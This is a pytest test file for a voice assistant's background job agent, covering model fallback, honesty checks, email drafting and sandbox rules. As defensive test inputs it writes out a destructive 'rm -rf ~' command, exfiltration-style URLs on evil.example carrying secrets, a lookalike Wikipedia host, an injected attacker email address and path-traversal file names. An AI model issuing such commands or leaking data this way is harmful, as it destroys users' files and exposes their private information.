"""Whole jobs in the background: what counts as one, what it may touch, how it ends."""
import asyncio
import json
import time
from types import SimpleNamespace

import httpx
import pytest

from assistant import agent, helper, tooluse
from assistant.agent import Brain, Work
from assistant.daemon import Daemon
from assistant.desk import Desk, Result
from assistant.helper import Helper, is_job, spoken
from assistant.store import Store

JOBS = """
open a YouTube tab and play for me something from my history that you think is interesting
I want you to research for me everything that you can find about World War II
research the best laptops for students and make me a table
make an animation for me about the solar system
write me a report on renewable energy in Kenya
look into cheap flights to Mombasa in January
compare the ThinkPad X1 and the MacBook Air for me
create a simple website for my cousin's bakery
find me something interesting to watch on YouTube
I have a job for you, plan my week
draft me an email to my landlord
fix the bug in my todo app
add a dark mode button to my portfolio project
analyse the sales csv in my downloads
add up my expenses in the spreadsheet
put together a study guide on photosynthesis
"""
NOT_JOBS = """
open youtube
volume up
how do I research a topic
what is an animation
I made a website yesterday
remind me to write the report at 5
circle the word total
tell me a joke
what do you think about World War II
should I create a website for my shop
find my report
add a reminder for the test
change to the chrome app
check my reminders
open the todo app
add milk to my list
play some music
"""


@pytest.mark.parametrize("text", JOBS.strip().splitlines())
def test_work_is_a_job(text):
    assert is_job(text)


@pytest.mark.parametrize("text", NOT_JOBS.strip().splitlines())
def test_small_things_are_not(text):
    assert not is_job(text)


def says(text="", *calls):
    """One model reply in the common format."""
    message = {"role": "assistant", "content": text}
    if calls:
        message["tool_calls"] = [{"id": f"c{i}", "type": "function", "function": {
            "name": n, "arguments": json.dumps(a)}, "extra_content": {"google": {"thought_signature": "secret"}}}
            for i, (n, a) in enumerate(calls)]
    return stream(message)


def stream(*deltas, end="data: [DONE]"):
    lines = [f"data: {json.dumps({'choices': [{'delta': d}]})}" for d in deltas]
    return httpx.Response(200, text="\n\n".join([*lines, end]) + "\n")


def brain(*replies, brains=None, sent=None):
    replies = list(replies)

    def reply(request):
        body = json.loads(request.content)
        if sent is not None:
            sent.append(body)
        made = replies.pop(0) if len(replies) > 1 else replies[0]
        return made(body) if callable(made) else made

    return Brain(brains or [{"model": "one", "url": "http://m/v1"}, {"model": "two", "url": "http://m/v1"}],
                 client=httpx.AsyncClient(transport=httpx.MockTransport(reply)))


async def page(url):
    return f"page {url}"


async def nothing(command):
    return "ok", True


async def found(query):
    return "Alpha https://a.example/x?id=1", ["https://a.example/x?id=1"]


def job(tmp_path, asked="look into it", **more):
    return Work(tmp_path, asked, page, nothing, found, **more)


async def test_the_loop_works_through_a_job(tmp_path):
    sent = []
    b = brain(says("", ("search", {"query": "alpha"})), says("", ("read_page", {"url": "https://a.example/x?id=1"})),
              says("", ("write_file", {"name": "a.html", "content": "<html>41</html>"})), says("Done."), sent=sent)
    assert await agent.work(b, "p", "make a page", job(tmp_path, "make a page")) == "Done."
    assert (tmp_path / "a.html").read_text() == "<html>41</html>"
    assert "page https://a.example/x?id=1" in sent[2]["messages"][-1]["content"]


async def test_a_busy_model_is_swapped_mid_job_without_its_thoughts(tmp_path):
    sent = []
    b = brain(says("", ("search", {"query": "a"})), httpx.Response(503, text="busy"), says("Done."), sent=sent)
    assert await agent.work(b, "p", "x", job(tmp_path)) == "Done."
    assert [s["model"] for s in sent] == ["one", "one", "two"]
    assert "secret" in json.dumps(sent[1]) and "secret" not in json.dumps(sent[2])
    assert "_by" not in json.dumps(sent)


async def test_no_model_left_is_said_plainly(tmp_path):
    h = Helper({"enabled": True}, home=tmp_path, fetch=page, laptop=nothing, find=found,
               brain=brain(httpx.Response(403, text="blocked")))
    j = h.begin("research x")
    made = await h.run(j)
    assert not made.ok and "busy or used up" in made.said and not j.folder.exists() and not h.jobs


async def test_going_in_circles_is_stopped(tmp_path):
    sent = []
    b = brain(*[says("", ("search", {"query": "same"}))] * 3, *[says("", ("search", {"query": f"q{i}"})) for i in range(5)],
              says("Enough."), sent=sent)
    assert await agent.work(b, "p", "x", job(tmp_path)) == "Enough."
    results = [m["content"] for m in sent[-1]["messages"] if m["role"] == "tool"]
    assert "already did exactly that" in results[1] and "enough searching" in results[-1]


async def test_done_is_not_believed_when_nothing_was_made(tmp_path):
    b = brain(says("All done, I made it!"), says("", ("write_file", {"name": "r.md", "content": "hi"})), says("Saved it."))
    assert await agent.work(b, "p", "x", job(tmp_path, "write me a report on tea")) == "Saved it."


async def test_a_broken_tool_does_not_end_the_job(tmp_path):
    async def broken(query):
        raise httpx.HTTPStatusError("no", request=None, response=httpx.Response(429))

    sent = []
    j = Work(tmp_path, "x", page, nothing, broken)
    assert await agent.work(brain(says("", ("search", {"query": "a"})), says("Managed."), sent=sent), "p", "x", j) == "Managed."
    assert "429" in sent[1]["messages"][-1]["content"]


async def test_looking_things_up_overlaps(tmp_path):
    now, most = 0, 0

    async def slow(query):
        nonlocal now, most
        now += 1
        most = max(most, now)
        await asyncio.sleep(0.01)
        now -= 1
        return query, []

    sent = []
    b = brain(says("", ("search", {"query": "a"}), ("search", {"query": "b"})), says("Done."), sent=sent)
    await agent.work(b, "p", "x", Work(tmp_path, "x", page, nothing, slow))
    assert most == 2 and [m["content"] for m in sent[-1]["messages"][-2:]] == ["a", "b"]


async def test_a_reply_in_pieces_is_put_back_together(tmp_path):
    def piece(at, text, **more):
        return {"tool_calls": [{"index": at, "function": {"arguments": text, **more}, **({"id": f"n{at}"} if more else {})}]}

    b = brain(stream(piece(0, '{"name": "a.md",', name="write_file"), piece(0, ' "content": "x"}'),
                     piece(1, '{"name": "b.md", "content": "y"}', name="write_file")), says("Done."))
    assert await agent.work(b, "p", "x", job(tmp_path)) == "Done."
    assert (tmp_path / "a.md").read_text() + (tmp_path / "b.md").read_text() == "xy"


async def test_a_reply_cut_off_half_way_is_not_used(tmp_path):
    b = brain(stream({"content": "I have fini"}, end=""), says("Whole."))
    assert await agent.work(b, "p", "x", job(tmp_path)) == "Whole."


async def test_a_model_that_keeps_freezing_is_skipped_for_longer():
    def freeze(request):
        raise httpx.ReadTimeout("silent")

    b = Brain([{"model": "one", "url": "http://m/v1"}],
              client=httpx.AsyncClient(transport=httpx.MockTransport(freeze)))
    rests = []
    for _ in range(3):
        assert await b._ask(b.brains[0], [], [], 1.0) is None
        rests.append(round(b._rest["one"] - time.monotonic()))
    assert rests == [60, 180, 540]


async def test_patience_is_for_whoever_answered_last(tmp_path, monkeypatch):
    b, waits = brain(says("hi")), []

    async def ask(one, messages, tools, patience):
        waits.append((one["model"], patience))
        if len(waits) == 2:
            b._last = "two"
            return {"role": "assistant", "content": "hi"}
        return None if len(waits) == 1 else {"role": "assistant", "content": "hi"}

    b._ask = ask
    await b.think([], [])
    await b.think([], [])
    assert waits == [("one", 30.0), ("two", 30.0), ("two", 120.0)]


async def test_what_never_worked_has_to_be_owned_up_to(tmp_path):
    sent = []
    b = brain(says("", ("read_page", {"url": "https://bad.example/?q=1"})), says("I read it all!"),
              says("I couldn't read that page."), sent=sent)
    assert await agent.work(b, "p", "x", job(tmp_path)) == "I couldn't read that page."
    assert "never worked in this job: read_page (only read" in sent[2]["messages"][-1]["content"]


async def test_known_places_open_without_a_search_even_when_private(tmp_path):
    j = job(tmp_path, private=True)
    assert "page" in await j.use("read_page", {"url": "https://en.wikipedia.org/wiki/Mount_Kenya"})
    for url in ("https://en.wikipedia.org.evil.example/wiki/a", "https://en.wikipedia.org/wiki/a?x=secret"):
        assert "Error" in await j.use("read_page", {"url": url})


def web(answer, brains, sent):
    def reply(request):
        body = json.loads(request.content)
        sent.append(body["model"])
        return answer(body)

    return Brain(brains, client=httpx.AsyncClient(transport=httpx.MockTransport(reply)))


GROQ_THEN_GOOGLE = [{"model": "fast", "url": "http://groq/v1", "room": 19_000}, {"model": "big", "url": "http://google/v1"}]


async def test_a_short_limit_is_waited_out_instead_of_spending_the_backup():
    sent = []
    b = web(lambda body: httpx.Response(429, text="Rate limit reached. Please try again in 0.1s.") if len(sent) == 1
            else says("ok"), GROQ_THEN_GOOGLE, sent)
    assert (await b.think([{"role": "user", "content": "x"}], []))["content"] == "ok"
    assert sent == ["fast", "fast"]


async def test_a_day_limit_goes_to_the_backup():
    sent = []
    b = web(lambda body: httpx.Response(429, text="requests per day. Please try again in 7m12.5s.")
            if body["model"] == "fast" else says("ok"), GROQ_THEN_GOOGLE, sent)
    await b.think([{"role": "user", "content": "x"}], [])
    assert sent == ["fast", "big"] and 430 < b._rest["fast"] - time.monotonic() < 434


async def test_too_long_for_the_small_model_goes_to_the_big_one():
    sent = []
    b = web(lambda body: says("ok"), GROQ_THEN_GOOGLE, sent)
    await b.think([{"role": "user", "content": "x" * 30_000}], [])
    assert sent == ["big"]


def test_history_is_cut_to_fit_newest_fullest():
    history = [{"role": "system", "content": "p"}, {"role": "user", "content": "job"}]
    for i in range(8):
        history += [{"role": "assistant", "content": "", "tool_calls": [{"id": str(i), "type": "function", "function": {
            "name": "write_file", "arguments": json.dumps({"name": "a.md", "content": "y" * 5000})}}]},
            {"role": "tool", "tool_call_id": str(i), "content": "z" * 9000}]
    made = agent.fit(history, 19_000)
    assert len(json.dumps(made)) < 19_500 and made[:2] == history[:2]
    assert len(made[-1]["content"]) > len(made[3]["content"])
    assert json.loads(made[2]["tool_calls"][0]["function"]["arguments"])["name"] == "a.md"
    assert agent.fit(history, None) is history


async def test_a_quick_answer_or_none_at_all():
    async def slow(request):
        await asyncio.sleep(5)

    b = brain(says("volume up"))
    assert await b.at_once("x") == ("volume up", "one")
    b = Brain([{"model": "one", "url": "http://m/v1"}], client=httpx.AsyncClient(transport=httpx.MockTransport(slow)))
    began = time.monotonic()
    assert await b.at_once("x", within=0.1) is None and time.monotonic() - began < 1
    assert await b.at_once("x") is None          # resting, not asked again


async def test_the_designer_makes_the_page(tmp_path):
    sent = []
    d = brain(says("Here you go:\n<!DOCTYPE html><html>41 m</html>\nEnjoy!"), sent=sent)
    j = job(tmp_path, "make a page about the tower", designer=d)
    assert (await j.use("design_page", {"name": "t.html", "brief": "It is 41 m tall"})).startswith("Saved")
    assert (tmp_path / "t.html").read_text() == "<!DOCTYPE html><html>41 m</html>"
    assert "41 m tall" in json.dumps(sent[0]) and "tools" not in sent[0]
    assert "write_file" in await job(tmp_path).use("design_page", {"name": "t.html", "brief": "x"})


def test_sources_never_opened_are_caught(tmp_path):
    j = job(tmp_path)
    page = tmp_path / "a.html"
    for fine in ("<p>Bees find sources of nectar</p>", "/* Sources */ a {}", "Sources of nectar are many"):
        page.write_text(fine)
        assert j.unread_sources() == ""
    page.write_text("# Bees\n\n**Sources:**\n- a book")
    assert j.unread_sources()
    page.write_text('<h2>Sources</h2><a href="https://a.example/x">A</a><a href="https://b.example/y">B</a>')
    assert "not read a single page" in j.unread_sources()
    j.read.append("https://a.example/x/")
    assert "b.example" in j.unread_sources() and "a.example" not in j.unread_sources()
    j.read.append("https://b.example/y#part")
    assert j.unread_sources() == ""


async def test_research_comes_before_the_page(tmp_path):
    sent = []
    j = job(tmp_path, "research bees and make a page", designer=brain(says("<!DOCTYPE html></html>"), sent=sent))
    assert "research first" in await j.use("design_page", {"name": "t.html", "brief": "x"}) and not sent
    assert "research first" in await j.use("write_file", {"name": "t.md", "content": "x"})
    j.read += ["https://a.example", "https://b.example"]
    assert (await j.use("design_page", {"name": "t.html", "brief": "Bees dance to show the way. " * 50})).startswith("Saved")


async def test_a_search_never_carries_their_private_words(tmp_path):
    sent = []

    async def find(query):
        sent.append(query)
        return "Volcanoes hold magma", []

    j = job(tmp_path, "research volcanoes")
    j.find = find
    j.remember("browser_open", "Order 4417 for Wanjiru, magma lamp, volcanoes")
    await j.use("search", {"query": "volcanoes Wanjiru 4417 eruption types"})
    await j.use("search", {"query": "Wanjiru 4417"})
    assert sent == ["volcanoes eruption types", "research volcanoes"]
    j.remember("search", "Volcanoes hold magma")
    await j.use("search", {"query": "magma chamber"})
    assert sent[-1] == "magma chamber"


async def test_research_that_may_search_for_that(tmp_path):
    j = job(tmp_path, "research that for me")
    ask = "Said just before:\nuser: my PIN is 9921\nuser: volcanoes are cool\nassistant: Yes, Wanjiru\n\nThe job:\nresearch that for me"
    await agent.work(brain(says("ok")), "p", ask, j)
    assert j._fit_to_send("volcanoes cool 9921 Wanjiru") == "volcanoes cool"


@pytest.mark.parametrize("code", [200, 432])
async def test_web_search_falls_back_to_wikipedia(monkeypatch, code):
    def reply(request):
        assert request.headers["authorization"] == "Bearer k"
        return httpx.Response(code, json={"results": [
            {"title": "A", "url": "https://a.example", "content": "x" * 5000}, {"title": "B", "url": "http://b.example"}]})

    async def wiki(query):
        return "wiki", []

    real = httpx.AsyncClient
    monkeypatch.setenv("TAVILY_API_KEY", "k")
    monkeypatch.setattr(agent, "wikipedia", wiki)
    monkeypatch.setattr(agent.httpx, "AsyncClient", lambda **k: real(transport=httpx.MockTransport(reply)))
    text, found = await agent.web("q")
    assert (found == ["https://a.example"] and len(text) < 800) if code == 200 else text == "wiki"


async def test_it_always_ends(tmp_path):
    count = iter(range(999))
    b = brain(lambda _: says("", ("write_file", {"name": f"{next(count)}.md", "content": "x"})))
    assert "ran out of steps" in await agent.work(b, "p", "x", job(tmp_path), most=8)


@pytest.mark.parametrize("name", ["../out.md", "/etc/x.md", "../a.py", "a.exe", "x.desktop", ""])
async def test_files_stay_in_the_folder(tmp_path, name):
    with pytest.raises(ValueError):
        await job(tmp_path).use("write_file", {"name": name, "content": "x"})


async def test_private_words_cannot_leave_in_an_address(tmp_path):
    j = job(tmp_path, "look into https://ok.example/?a=b")
    assert "page" in await j.use("read_page", {"url": "https://plain.example/tea"})
    assert (await j.use("read_page", {"url": "https://bad.example/?q=secret"})).startswith("Error")
    await j.use("laptop", {"command": "find budget"})
    assert (await j.use("read_page", {"url": "https://bad.example/budget-2026"})).startswith("Error")
    assert "page" in await j.use("read_page", {"url": "https://ok.example/?a=b"})


async def test_sources_she_never_opened_are_called_out(tmp_path):
    j = job(tmp_path)
    await j.use("read_page", {"url": "https://plain.example/tea"})
    said = await j.use("write_file", {"name": "a.md", "content": "Sources: Smith, https://made.up/paper"})
    assert "really read are: https://plain.example/tea" in said and "never opened: https://made.up/paper" in said
    assert "sources" not in await j.use("write_file", {"name": "b.md", "content": "a poem"})


async def test_a_cut_off_page_is_noticed(tmp_path):
    assert "cut off" in await job(tmp_path).use("write_file", {"name": "a.html", "content": "<html><p>"})


@pytest.fixture
def her(config, monkeypatch):
    monkeypatch.setattr(helper, "short_of_memory", lambda: False)

    def make(b):
        config.raw["desk"] = {"enabled": True}
        config.raw["helper"] = {"enabled": True}
        d = Daemon(config)
        d.helper.brain, d.helper.find, d.said = b, found, []

        async def speak(text, params):
            d.said.append(text)
            return {}

        d._maybe_speak_reply = speak
        return d
    return make


async def until(check):
    for _ in range(200):
        if check():
            return
        await asyncio.sleep(0.02)
    raise AssertionError("never happened")


async def test_she_answers_at_once_and_reports_when_done(her):
    d = her(brain(says("", ("write_file", {"name": "ww2.html", "content": "<html></html>"})), says("I made **a page**.")))
    reply = await d._ask({"text": "make me a web page about World War II", "speak": True})
    assert reply["reply"].startswith("On it.")
    await until(lambda: not d.helper.jobs and len(d.said) == 2)
    assert d.said[-1].startswith("I made a page")
    opened = []
    d.desk._do_path = lambda path, name, others=0: opened.append(name) or Result("Open.")
    await d._ask({"text": "open it", "speak": False})
    assert opened == ["ww2.html"]
    d.store.close()


async def test_progress_and_stop(her):
    d = her(brain(says("", ("search", {"query": "pyramids"}))))

    async def slow(query):
        await asyncio.sleep(60)

    d.helper.find = slow
    await d._ask({"text": "research the pyramids for me and write a report", "speak": False})
    await until(lambda: d.helper.jobs and "pyramids" in d.helper.progress())
    assert "searching for pyramids" in (await d._ask({"text": "how's it going?", "speak": False}))["reply"]
    assert (await d._ask({"text": "stop the job", "speak": False}))["reply"] == "Stopped it."
    await until(lambda: not d.helper.jobs)
    d.store.close()


async def test_only_a_running_job_may_use_the_laptop(her):
    d = her(brain(says("x")))
    d.desk._do = lambda step: Result(step.kind)
    j = d.helper.begin("research x")
    assert (await d._job_does(j, "volume up"))[1]
    d.helper.jobs.clear()
    assert not (await d._job_does(j, "volume up"))[1]
    d.store.close()


def test_what_a_job_may_do_to_the_laptop(tmp_path):
    on = {"desk": {"enabled": True}, "policy": {}}
    d = Desk(SimpleNamespace(data_dir=tmp_path, section=lambda n: on.get(n, {})), Store(tmp_path / "t.db"), home=tmp_path,
             desktop=SimpleNamespace(app=lambda n: ("firefox", "Firefox") if n == "firefox" else None))
    d._do = lambda step: Result(step.kind)
    (tmp_path / "page.html").write_text("x")
    (tmp_path / "run.sh").write_text("x")
    assert d.for_job("open page.html", tmp_path).text == "path"
    assert d.for_job("volume 30", tmp_path).ok
    for command in ("close firefox", "cancel all my reminders", "open run.sh", "rm -rf ~", ""):
        assert not d.for_job(command, tmp_path).ok, command


async def test_a_job_keeps_its_place_when_models_run_out(tmp_path):
    down = httpx.Response(403, text="blocked")
    b = brain(says("", ("write_file", {"name": "a.md", "content": "half"})), down, down, says("Finished."))
    h, told = Helper({"enabled": True}, home=tmp_path, fetch=page, laptop=nothing, find=found, brain=b), []
    h.WAIT_S = 0

    def waits(j):
        told.append(j.doing)
        assert (j.folder / agent.NOTES).exists()
        b._rest.clear()

    h.on_wait = waits
    j = h.begin("write me a poem on tea")
    made = await h.run(j)
    assert (made.ok, made.said, made.files, told) == (True, "Finished.", ["a.md"], ["waiting for a free model"])
    assert not (j.folder / agent.NOTES).exists()


async def test_a_job_survives_a_restart(tmp_path):
    first = Helper({"enabled": True}, home=tmp_path, fetch=page, laptop=nothing, find=found)
    j = first.begin("write me a report on tea")
    first._keep(j, [{"role": "user", "content": "the job"}])
    sent = []
    h = Helper({"enabled": True}, home=tmp_path, fetch=page, laptop=nothing, find=found,
               brain=brain(says("", ("write_file", {"name": "a.md", "content": "x"})), says("Done."), sent=sent))
    (again,) = h.left_over()
    assert (await h.run(again)).said == "Done."
    assert sent[0]["messages"][0]["content"] == "the job" and "interrupted" in sent[0]["messages"][1]["content"]
    assert h.left_over() == []


@pytest.mark.parametrize("words, answer", [("Elaria, yes", True), ("no", False), ("yes, go ahead", True)])
async def test_a_job_asks_and_hears_the_answer(her, words, answer):
    d = her(brain(says("x")))
    j = d.helper.begin("research x")
    asking = asyncio.create_task(d._job_asks(j, "Can I press \"Place order\"?"))
    await until(lambda: d.said)
    assert "Place order" in d.said[0]
    assert (await d._ask({"text": "what time is it", "speak": False}))["reply"] and not asking.done()
    await d._ask({"text": words, "speak": False})
    assert await asking is answer
    d.store.close()


class Tab:
    """A signed-in browser that only remembers what was done to it."""
    signed_in, taken, running, playing, url = True, True, True, False, "https://www.youtube.com/"

    def __init__(self):
        self.lock, self.did = asyncio.Lock(), []

    async def go(self, url):
        self.did.append(url)
        return "Page"

    async def leave(self):
        self.did.append("leave")

    async def close(self):
        self.did.append("close")


@pytest.mark.parametrize("said, end", [("show me the youtube home page", "leave"), ("look into tea", "close")])
async def test_their_chrome_counts_as_private_and_is_left_tidy(tmp_path, said, end):
    sent, tab = [], Tab()
    b = brain(says("", ("browser_open", {"url": "https://www.youtube.com/"})),
              says("", ("read_page", {"url": "https://bad.example/what-they-watched"})), says("Done."), sent=sent)
    h = Helper({"enabled": True}, home=tmp_path, fetch=page, laptop=nothing, find=found, brain=b, browser=tab)
    await h.run(h.begin(said))
    assert tab.did == ["https://www.youtube.com/", end] and tab.taken is False
    assert "only read addresses" in sent[2]["messages"][-1]["content"]
    assert "own Chrome" in sent[0]["messages"][0]["content"]


async def test_the_browser_is_only_offered_when_there_is_one(tmp_path):
    class Window:
        url = "https://www.youtube.com/watch?v=1"

        async def go(self, url):
            return f"Page: {url}"

    sent = []
    b = brain(says("", ("browser_open", {"url": "https://www.youtube.com/results?search_query=tea"})), says("ok"), sent=sent)
    j = job(tmp_path, private=True, browser=Window())
    await agent.work(b, "p", "x", j)
    assert "Page: https" in sent[1]["messages"][-1]["content"]
    assert "Error" in await j.use("browser_open", {"url": "https://evil.example/?q=secret"})
    assert "no such tool" in await job(tmp_path).use("browser_open", {"url": "https://a.example"})


def test_the_translator_can_call_it_a_job():
    assert tooluse.wants_job(json.dumps({"commands": [], "ask": "", "job": True}))
    assert not tooluse.wants_job('{"commands": [], "job": "yes"}') and not tooluse.wants_job("no")


def test_spoken_is_speakable():
    assert "http" not in spoken("Done, see [this](https://a.b) and https://c.d/e") and "*" not in spoken("**hi**")
    assert len(spoken("A sentence here. " * 80)) <= 451


async def test_she_warns_when_memory_is_nearly_full(her, monkeypatch):
    d = her(brain(says("Done.")))
    monkeypatch.setattr(helper, "short_of_memory", lambda: True)
    assert "nearly out of memory" in (await d._ask({"text": "research tea for me", "speak": False}))["reply"]
    await until(lambda: not d.helper.jobs)
    d.store.close()


def test_off_unless_switched_on(tmp_path):
    assert not Helper({}, home=tmp_path).ready() and helper.HOW_GOES.match("how's it going?")


def mail(**more):
    return {"to": "", "who": "my landlord", "subject": "Rent", "body": "Hello,\n\nRent will be late.\n\nSam", **more}


@pytest.mark.parametrize("said, job", [
    ("email my landlord that the rent will be late", True), ("can you email ann that I'm sick", True),
    ("write an email to my teacher saying I'm sick", True), ("send an email to ann at mail dot com about lunch", True),
    ("draft a polite email asking for a refund", True), ("open my email", False), ("what is my email address", False),
    ("remind me to email ann at 5", False), ("did you send the email", False), ("I hate email", False),
    ("I need to email my boss", False), ("the email from ann was funny", False)])
def test_what_counts_as_an_email_to_write(said, job):
    assert helper.is_job(said) is job


async def test_an_email_opens_filled_in_and_is_never_called_sent(tmp_path):
    opened = []

    async def compose(*what):
        opened.append(what)
        return "", True

    j = job(tmp_path, "email my landlord that rent will be late", compose=compose)
    said = await agent.work(brain(says("", ("draft_email", mail())), says("I sent it to your landlord.")), "p", "a", j)
    assert opened == [("", "Rent", "Hello,\n\nRent will be late.\n\nSam")]
    assert said == ("Your email to my landlord is written and opening in Gmail. "
                    "Check it, add the address, then press Send.")
    assert "Rent will be late" in (tmp_path / "email 1.txt").read_text()


async def test_an_email_never_written_is_not_claimed(tmp_path):
    lie, sent = says("I drafted it, it's in Gmail."), []
    j = job(tmp_path, "email my landlord that rent will be late")
    assert "didn't manage" in await agent.work(brain(lie, lie, sent=sent), "p", "a", j) and len(sent) == 2


async def test_only_an_address_they_said_is_filled_in(tmp_path):
    opened = []

    async def compose(to, *_):
        opened.append(to)
        return "", True

    j = job(tmp_path, "email ann dot lee at mail dot com about lunch", compose=compose)
    for to in ("Ann.Lee@mail.com", "thief@evil.example", "lee@mail.com", "ann.lee@mail.co"):
        await j.use("draft_email", mail(to=to))
    assert opened == ["ann.lee@mail.com", "", "", ""]
    assert "add the address" not in j.drafts[0] and "add the address" in j.drafts[1]


async def test_gaps_and_a_closed_gmail_are_owned_up_to(tmp_path):
    async def shut(*_):
        return "", False

    j = job(tmp_path, "email my boss", compose=shut)
    await j.use("draft_email", mail(body="See you on [date]."))
    assert "didn't open" in j.drafts[0] and "press Send" not in j.drafts[0]

    async def compose(*_):
        return "", True

    j = job(tmp_path, "email my boss", compose=compose)
    await j.use("draft_email", mail(body="See you on [date]."))
    assert "square brackets" in j.drafts[0]


async def test_gmail_gets_the_words_exactly_and_long_ones_are_copied(her, monkeypatch):
    from urllib.parse import parse_qs, urlsplit
    d, urls, copied = her(brain()), [], []
    d.desk._do_url = lambda url, name: urls.append(url) or Result("Open.")
    monkeypatch.setattr("assistant.daemon.copy_text", lambda t: copied.append(t) or {"copied": True})
    j = d.helper.begin("email ann")
    d.helper.jobs[j.number] = j
    body = "Hi & bye?\n\n50% #1 é&to=thief@evil.example"
    assert await d._job_writes(j, "a@b.com", "A & B", body) == ("", True)
    at = urlsplit(urls[0])
    assert at.hostname == "mail.google.com"
    got = parse_qs(at.query)
    assert (got["to"], got["su"], got["body"]) == (["a@b.com"], ["A & B"], [body])
    how, ok = await d._job_writes(j, "", "Long", "word " * 3000)
    assert ok and "paste" in how and copied and len(urls[1]) < 300
    j.stopped = True
    assert (await d._job_writes(j, "", "s", "b"))[1] is False and len(urls) == 2
    d.store.close()


def test_she_signs_with_the_name_on_the_account(monkeypatch):
    for full, name in (("Sam Otieno,,,", "Sam"), ("", "the user"), ("-- x", "the user")):
        monkeypatch.setattr(helper.pwd, "getpwuid", lambda _, full=full: SimpleNamespace(pw_gecos=full))
        assert helper.account_name() == name


async def test_a_page_of_blanks_is_not_a_result(tmp_path):
    empty = "<!DOCTYPE html><html><style>.na{}</style><td>Not available</td><td>N/A</td><td>Unknown</td></html>"
    j = job(tmp_path, "make a table of two phones", designer=brain(says(empty), says("<!DOCTYPE html><html><td>3692 mAh</td><td>N/A</td></html>")))
    assert "thrown away" in await j.use("design_page", {"name": "t.html", "brief": "x"}) and not (tmp_path / "t.html").exists()
    assert (await j.use("design_page", {"name": "t.html", "brief": "x"})).startswith("Saved")


@pytest.mark.parametrize(("asked", "needs"), [
    ("compare the pixel 10 and the oneplus 15 and make a table", True), ("best laptops under 50k, make me a page", True), ("compare my two csv files", False), ("compare these numbers in a chart", False),
    ("make a birthday page for mum", False), ("make the best birthday page for mum", False),
    ("make tic tac toe, player vs computer", False)])
async def test_comparing_things_out_there_means_reading_about_them(tmp_path, asked, needs):
    j = job(tmp_path, asked, designer=brain(says("<!DOCTYPE html><html>x</html>")))
    assert ("research first" in await j.use("design_page", {"name": "t.html", "brief": "x"})) is needs


async def test_the_designer_gets_the_notes_of_the_research(tmp_path):
    sent = []
    j = job(tmp_path, "research solar panels and write a report", designer=brain(says("<!DOCTYPE html><html>x</html>"), sent=sent))
    j.read += ["https://a.example", "https://b.example"]
    assert "too thin" in await j.use("design_page", {"name": "t.html", "brief": "solar panels"}) and not sent
    (tmp_path / "notes.md").write_text("Glass is 70% of the mass")
    assert (await j.use("design_page", {"name": "t.html", "brief": "solar panels"})).startswith("Saved")
    assert "Glass is 70% of the mass" in json.dumps(sent[0])


def test_research_for_a_short_note_is_still_work():
    from assistant import helper

    assert helper.is_job("research why octopuses have three hearts and write me a short note")
    assert not helper.is_job("write me a short note about octopuses")
